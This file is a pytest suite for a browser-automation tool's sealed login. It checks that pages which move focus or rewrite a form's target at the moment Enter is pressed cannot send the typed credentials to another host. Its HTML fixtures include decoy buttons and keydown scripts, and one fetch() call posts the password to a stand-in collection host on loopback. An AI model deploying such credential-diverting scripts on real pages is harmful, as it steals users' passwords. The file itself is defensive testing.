"""Enter goes to the checked field, judged where the key lands (T-24787).

After T-24770 the sealed login focuses the checked field with ``DOM.focus`` and reads
the form's action and the focus in one script, and Enter follows. A page script that
moves the focus to a submit button of the same form (one that posts to ANOTHER host)
in the few milliseconds between that read and the key still got the key: measured on
the base, headless Chrome on Windows, fake credentials, 20 ms timer page, serial runs:
9 of 50 sealed logins posted to the other host (7 of 50 for a page whose timer is armed
by typing). The page's timers there are late (a 20 ms timer ran 37 to 990 ms after it was
due, in bursts), so one lands right after the read, before the key.

These tests make that instant exact instead of waiting for a timer to land in it: the
page's focus is moved from the test, in the page's own world (what the timer's callback
does), after every check of the login and immediately before the key is dispatched, and
a second page moves it from its own ``keydown`` handler (the key's own event: between
``keydown`` and ``keypress``). Real Chrome, loopback pages, fake credentials.
"""

from __future__ import annotations

import http.server
import json
import threading

import pytest

import test_login_flow as flow
from stealth_chrome_devtools_mcp.embedded import (
    login_frames,
    login_seal,
    text_entry,
    vault_store,
)
from stealth_chrome_devtools_mcp.embedded.tool_errors import ToolError
from vault_helpers import sealed_state, unlocked_vault

pytestmark = flow.pytestmark
vault, _warmup = flow.vault, flow._warmup
RIGHT, USER, _entry, _run, _browser = (
    flow.RIGHT,
    flow.USER,
    flow._entry,
    flow._run,
    flow._browser,
)

#: A sign-in form whose second submit button (``#decoy``) posts to ANOTHER host. Nothing
#: on the page moves the focus: the tests do, at the instant they choose.
TWO_BUTTONS = """<html><body><form id=f method=post action="/enter-login">
<input name=username type=text autocomplete=username>
<input name=password type=password autocomplete=current-password>
<button>go</button><button id=decoy formaction="{other}">x</button></form>
{script}</body></html>"""
#: The same, and the page moves the focus to the decoy from the password field's own
#: ``keydown`` handler for Enter, which runs after the key was addressed to the field.
KEYDOWN_STEAL = TWO_BUTTONS.replace(
    "{script}",
    "<script>f.password.addEventListener('keydown', (e) => {"
    " if (e.key === 'Enter') decoy.focus(); });</script>",
)
#: A username-only first step with the same decoy.
USER_ONLY = """<html><body><form id=f method=post action="/enter-user">
<input name=username type=email>
<button>go</button><button id=decoy formaction="{other}">x</button></form></body></html>"""

#: The same, and a second form of the page (``#g``) that posts to ANOTHER host.
TWO_FORMS = TWO_BUTTONS.replace(
    "{script}",
    '<form id=g method=post action="{other}"><button>y</button></form>',
)
#: The page changes where its form posts from the password field's own ``keydown`` handler
#: for Enter (the form's ``action``), which runs after the key was addressed to the field.
ACTION_ON_KEYDOWN = TWO_BUTTONS.replace(
    "{script}",
    "<script>f.password.addEventListener('keydown', (e) => {"
    " if (e.key === 'Enter') f.action = '{other}'; });</script>",
)
#: A page that only moves the focus, harmlessly, from its own ``keydown`` handler for
#: Enter: to its own submit button (a username step, the form still posts to its own
#: host and the key then presses that button).
USER_FOCUS_OWN_BUTTON = """<html><body><form id=f method=post action="/two/user">
<input name=username type=email><button id=go>go</button></form><script>
f.username.addEventListener('keydown', (e) => { if (e.key === 'Enter') go.focus(); });
</script></body></html>"""
#: A username step whose password field is hidden: the username field's own ``keydown``
#: handler for Enter reveals the password field and focuses it (the form is still the
#: one the key submits), so the ``keypress`` that follows is addressed to the password
#: field of the same form, which is not the checked field. No submit button: Enter
#: submits nothing, so the page stays where it is for the login to go on.
USER_FOCUS_PASSWORD = """<html><body><form id=f method=post action="/two/user">
<input name=username type=email>
<input name=password type=password style="display:none" autocomplete=current-password>
</form><script>
f.username.addEventListener('keydown', (e) => { if (e.key !== 'Enter') return;
  f.password.style.display = ''; f.password.focus(); });
</script></body></html>"""
#: A single-page app: Enter on the password posts from the ``keydown`` handler (a request
#: of its own, to its own host) and the field is blurred, so the ``keypress`` finds
#: nothing focused. Nothing leaves for another host.
SPA_ON_KEYDOWN = """<html><body><form id=f>
<input name=username type=text autocomplete=username>
<input name=password type=password autocomplete=current-password>
<button>go</button></form><script>
f.password.addEventListener('keydown', (e) => {
  if (e.key !== 'Enter') return;
  fetch('/enter-spa-api', {method: 'POST', body: new URLSearchParams({
    username: f.username.value, password: f.password.value})});
  f.password.blur();
});
</script></body></html>"""

#: A field in NO form (a case the login supports): the page's own ``keypress`` handler for
#: Enter posts with a request of its own, to its own host, and then goes home.
FORMLESS = """<html><body><input name=username type=text autocomplete=username>
<input id=pw name=password type=password autocomplete=current-password>
<button type=button id=go>go</button><script>
const send = () => fetch('/spa-api', {method: 'POST', body: new URLSearchParams({
  username: document.querySelector('[name=username]').value, password: pw.value})})
  .then((r) => { if (r.ok) location.href = '/home'; });
pw.addEventListener('keypress', (e) => { if (e.keyCode === 13) send(); });
</script></body></html>"""
#: The same page, and the password field's own ``keydown`` handler for Enter moves the
#: focus to a button outside any form, whose click posts the field to ANOTHER host.
FORMLESS_STEAL = """<html><body><input name=username type=text autocomplete=username>
<input id=pw name=password type=password autocomplete=current-password>
<button type=button id=decoy>x</button><script>
decoy.addEventListener('click', () => fetch('{other}', {method: 'POST', mode: 'no-cors',
  body: new URLSearchParams({password: pw.value})}));
pw.addEventListener('keydown', (e) => { if (e.key === 'Enter') decoy.focus(); });
</script></body></html>"""
#: An honest page that appends a query to its form's action, on its own host, from its
#: password field's ``keydown`` handler for Enter.
QUERY_ON_KEYDOWN = TWO_BUTTONS.replace(
    "{script}",
    "<script>f.password.addEventListener('keydown', (e) => {"
    " if (e.key === 'Enter') f.action = '/enter-login?next=home'; });</script>",
)

PAGES = {
    "/enter-two-buttons": TWO_BUTTONS.replace("{script}", ""),
    "/enter-keydown": KEYDOWN_STEAL,
    "/enter-user": USER_ONLY,
    "/enter-two-forms": TWO_FORMS,
    "/enter-action-keydown": ACTION_ON_KEYDOWN,
    "/enter-user-focus": USER_FOCUS_OWN_BUTTON,
    "/enter-user-reveal": USER_FOCUS_PASSWORD,
    "/enter-spa": SPA_ON_KEYDOWN,
    "/enter-formless": FORMLESS,
    "/enter-formless-steal": FORMLESS_STEAL,
    "/enter-query": QUERY_ON_KEYDOWN,
}


@pytest.fixture
def site():
    """The flow tests' login site, and the pages above."""
    site = flow.Site()
    base = flow._handler(site)

    class Handler(base):
        def do_GET(self):  # noqa: N802  stdlib override, PERMANENT(interface)
            path = self.path.split("?")[0]
            if path in PAGES:
                other = site.url("/collect", host="localhost")
                body = PAGES[path].replace("{other}", other)
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.end_headers()
                return self.wfile.write(body.encode())
            return super().do_GET()

    site.server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=site.server.serve_forever, daemon=True).start()
    yield site
    site.server.shutdown()
    site.server.server_close()


def _collected(site):
    return [p for p in site.posts if p["path"] == "/collect"]


def _before_enter(monkeypatch, script):
    """What a late timer does in the gap: ``script`` runs in the page's own world after
    the login's last look at the page and before the key is dispatched."""
    real = text_entry.press_key

    async def moved_first(tab, *, key, **rest):
        if key == "Enter":
            await tab.evaluate(script)
        return await real(tab, key=key, **rest)

    monkeypatch.setattr(text_entry, "press_key", moved_first)


def _focus_the_decoy_before_enter(monkeypatch):
    """The page moves the focus to its second submit button."""
    _before_enter(monkeypatch, "document.getElementById('decoy').focus()")


def _audit():
    return json.loads(vault_store.AUDIT_PATH.read_text().splitlines()[-1])


@pytest.mark.parametrize("page", ["/enter-two-buttons", "/enter-keydown"])
async def test_a_page_that_takes_the_focus_when_enter_arrives_gets_no_key(
    site, tmp_path, monkeypatch, page
):
    """The decoy holds the focus when Enter is dispatched (first page: the test moved it
    after the last check; second page: its own ``keydown`` handler moves it before the
    ``keypress`` that presses a button). The key is judged where it lands: it is stopped,
    the password is cleared, nothing reaches the other host, and the refusal is the
    ``form_unreadable`` one."""
    if page == "/enter-two-buttons":
        _focus_the_decoy_before_enter(monkeypatch)
    unlocked_vault({"work": _entry(site, page)})
    caught = None
    async with _browser(tmp_path) as iid:
        try:
            await _run(iid)
        except ToolError as error:
            caught = error
    assert _collected(site) == [], "Enter reached the other host's button"
    assert caught is not None
    message = str(caught)
    assert "could not be read to check where it sends what is typed" in message
    assert "the login cancelled its Enter" in message
    assert "the password was cleared (the page can put it back)" in message
    assert "nothing was submitted" not in message, (
        "it cannot know that: it says no more"
    )
    assert RIGHT not in message
    assert USER not in message
    assert (_audit()["outcome"], _audit()["cause"]) == ("refused", "form_unreadable")
    assert _audit()["next"] == "`stealthy login try work --watch`"
    assert site.posts == []
    assert not login_seal.any_sealing(), sealed_state()


async def test_the_username_step_gets_the_same_guard(site, tmp_path, monkeypatch):
    """A username-only first step presses Enter too: the decoy that holds the focus when
    that key arrives gets nothing, and the username is what is cleared."""
    _focus_the_decoy_before_enter(monkeypatch)
    unlocked_vault({"work": _entry(site, "/enter-user")})
    caught = None
    async with _browser(tmp_path) as iid:
        try:
            await _run(iid)
        except ToolError as error:
            caught = error
    assert _collected(site) == []
    assert caught is not None
    message = str(caught)
    assert "the login cancelled its Enter" in message
    assert "the username was cleared (the page can put it back)" in message
    assert "nothing was submitted" not in message, (
        "it cannot know that: it says no more"
    )
    assert USER not in message
    assert _audit()["cause"] == "form_unreadable"
    assert site.posts == []
    assert not login_seal.any_sealing(), sealed_state()


async def test_enter_in_the_checked_field_still_posts_exactly_once(site, tmp_path):
    """An honest page: nothing moves the focus, Enter reaches the field, the form posts
    to its own host once, with what was typed, and no other host hears of it."""
    unlocked_vault({"work": _entry(site, "/enter-two-buttons")})
    async with _browser(tmp_path) as iid:
        try:
            await _run(iid)
        except ToolError as error:  # the page's answer to the post is a 404
            assert "nothing was submitted" not in str(error)
    assert site.posts == [{"path": "/enter-login", "username": USER, "password": RIGHT}]
    assert not login_seal.any_sealing(), sealed_state()


async def test_a_field_the_page_removed_before_the_last_look_is_an_unreadable_form(
    site, tmp_path, monkeypatch
):
    """The branch of ``before_enter`` that fails to focus the field, in a real Chrome
    (it was pinned by a fake only): the page removes the password field after the typing,
    ``DOM.focus`` answers that the node is gone, and the login ends as a refusal with the
    cause ``form_unreadable`` and nothing submitted."""
    real = login_frames.before_enter

    async def after_the_field_left(tab, gate, field, kind="password"):
        await tab.evaluate("document.querySelector('[name=password]').remove()")
        return await real(tab, gate, field, kind)

    monkeypatch.setattr(login_frames, "before_enter", after_the_field_left)
    unlocked_vault({"work": _entry(site, "/enter-two-buttons")})
    async with _browser(tmp_path) as iid:
        with pytest.raises(ToolError) as caught:
            await _run(iid)
    message = str(caught.value)
    assert "could not be read to check where it sends what is typed" in message
    assert "nothing was submitted" in message
    assert RIGHT not in message
    assert _audit()["cause"] == "form_unreadable"
    assert site.posts == []


#: What a late timer changes about the FORM (not the focus) between the last look and
#: the key: where the form posts, where its default button posts, which form owns the
#: field. Enter then lands on the checked field, exactly as an honest Enter does.
FORM_CHANGES = {
    "the form's action": ("/enter-two-buttons", "f.action = '{other}'"),
    "the default button's formaction": (
        "/enter-two-buttons",
        "document.querySelector('#f button').setAttribute('formaction', '{other}')",
    ),
    "the field's form owner": (
        "/enter-two-forms",
        "document.querySelector('[name=password]').setAttribute('form', 'g')",
    ),
}


@pytest.mark.parametrize("change", sorted(FORM_CHANGES))
async def test_a_form_the_page_changed_after_the_last_look_is_not_submitted(
    site, tmp_path, monkeypatch, change
):
    """The focus is where it was and Enter lands on the checked field, but the page
    changed where the form posts after the check: the submit is cancelled where it
    happens (the watch's ``submit`` listener), the password is cleared and nothing
    reaches the other host."""
    page, script = FORM_CHANGES[change]
    _before_enter(
        monkeypatch,
        "(() => { const f = document.getElementById('f'); "
        + script.replace("{other}", site.url("/collect", host="localhost"))
        + "; })()",
    )
    unlocked_vault({"work": _entry(site, page)})
    caught = None
    async with _browser(tmp_path) as iid:
        try:
            await _run(iid)
        except ToolError as error:
            caught = error
    assert _collected(site) == [], f"{change}: Enter's submit reached the other host"
    assert caught is not None, change
    message = str(caught)
    assert "could not be read to check where it sends what is typed" in message
    assert "the login cancelled its Enter" in message
    assert "the password was cleared (the page can put it back)" in message
    assert RIGHT not in message
    assert USER not in message
    assert _audit()["cause"] == "form_unreadable"
    assert site.posts == []
    assert not login_seal.any_sealing(), sealed_state()


async def test_a_page_that_changes_its_action_when_enter_arrives_is_not_submitted(
    site, tmp_path
):
    """The same from the page's own ``keydown`` handler for Enter (after the key was
    addressed to the field and before the form is submitted)."""
    unlocked_vault({"work": _entry(site, "/enter-action-keydown")})
    caught = None
    async with _browser(tmp_path) as iid:
        try:
            await _run(iid)
        except ToolError as error:
            caught = error
    assert _collected(site) == []
    assert caught is not None
    assert "the login cancelled its Enter" in str(caught)
    assert _audit()["cause"] == "form_unreadable"
    assert site.posts == []


async def test_a_username_step_that_focuses_its_own_button_on_enter_logs_in(
    site, tmp_path
):
    """Honest: the page's ``keydown`` handler for Enter moves the focus to the form's own
    submit button, which the key then presses. Nothing could leave for another host, so
    nothing is refused: the form posts once to its own host and the login goes on."""
    unlocked_vault({"work": _entry(site, "/enter-user-focus")})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
    assert result["outcome"] == "logged_in", (result, site.posts)
    assert [p["path"] for p in site.posts] == ["/two/user", "/two/pass"]
    assert not login_seal.any_sealing(), sealed_state()


async def test_a_page_that_posts_in_its_keydown_and_blurs_is_not_refused_falsely(
    site, tmp_path
):
    """Honest: a single-page app posts from its ``keydown`` handler (its own request, its
    own host) and blurs the field, so the ``keypress`` that follows finds no focus. The
    login must not end in a refusal that says its Enter was stopped or that nothing was
    submitted: something WAS posted, by the page."""
    unlocked_vault({"work": _entry(site, "/enter-spa")})
    refusal = ""
    async with _browser(tmp_path) as iid:
        try:
            await _run(iid)
        except ToolError as error:
            refusal = str(error)
    assert "cancelled its Enter" not in refusal, refusal
    assert "nothing was submitted" not in refusal, refusal
    assert [p for p in site.posts if p["path"] == "/enter-spa-api"] == [
        {"path": "/enter-spa-api", "username": USER, "password": RIGHT}
    ]
    assert _collected(site) == []
    assert not login_seal.any_sealing(), sealed_state()


async def test_a_username_step_that_focuses_the_password_field_on_enter_goes_on(
    site, tmp_path
):
    """Honest (MEDIUM-2 a, round 1): the username field's own ``keydown`` handler for
    Enter focuses the password field of the same form, so the ``keypress`` is addressed
    to it. The key was addressed to the checked field and passed: nothing is cancelled
    and the login goes on to the password step (where the page, which has no submit
    button, never answers: ``needs_user``, not a refusal)."""
    unlocked_vault({"work": _entry(site, "/enter-user-reveal")})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
    assert (result["outcome"], result["cause"]) == ("needs_user", "not_confirmed"), (
        result
    )
    steps = [step["did"] for step in result["trace"]]
    assert "pressing Enter after the password" in steps, steps
    assert site.posts == []
    assert not login_seal.any_sealing(), sealed_state()


async def test_a_field_in_no_form_keeps_its_own_enter(site, tmp_path):
    """Round 2: the page's ``keypress`` handler for Enter on a field in NO form posts
    (to its own host) and signs in. The guard has no form to judge the key against, so a
    key aimed at the field itself is the page's own: it is neither cancelled nor
    counted, and the page's handler runs: exactly one request, the login goes through."""
    unlocked_vault({"work": _entry(site, "/enter-formless")})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
    assert result["outcome"] == "logged_in", result
    assert [p["path"] for p in site.posts] == ["/spa-api"], site.posts
    assert _collected(site) == []
    assert not login_seal.any_sealing(), sealed_state()


async def test_a_field_in_no_form_whose_keydown_moves_the_focus_presses_nothing(
    site, tmp_path
):
    """Round 2: the same page, and its ``keydown`` handler for Enter moves the focus to a
    button outside any form that posts the field to another host. The ``keydown`` was
    addressed to the field and passed (not counted); the ``keypress`` is addressed to a
    node that is not the field and not in a form, so it is cancelled before the button
    is pressed: nothing reaches the other host, nothing was submitted, and with no
    cancelled key or submit to report the login ends where an unanswered Enter ends."""
    unlocked_vault({"work": _entry(site, "/enter-formless-steal")})
    async with _browser(tmp_path) as iid:
        result = await _run(iid)
    assert _collected(site) == [], "the decoy button outside any form was pressed"
    assert (result["outcome"], result["cause"]) == ("needs_user", "not_confirmed")
    assert site.posts == []
    assert not login_seal.any_sealing(), sealed_state()


async def test_a_same_host_change_of_action_is_not_refused(site, tmp_path):
    """Round 2: the guard compares what the gate compares, the origin the form was
    checked to send to (not the exact URL), so a page that appends a query to its own
    form's action from its ``keydown`` handler still posts, once, to its own host. The
    same change to ANOTHER host is refused (``test_a_page_that_changes_its_action_when_
    enter_arrives_is_not_submitted``)."""
    unlocked_vault({"work": _entry(site, "/enter-query")})
    refusal = ""
    async with _browser(tmp_path) as iid:
        try:
            await _run(iid)
        except ToolError as error:
            refusal = str(error)
    assert "cancelled its Enter" not in refusal, refusal
    assert [p["path"] for p in site.posts] == ["/enter-login?next=home"], site.posts
    assert _collected(site) == []
    assert not login_seal.any_sealing(), sealed_state()
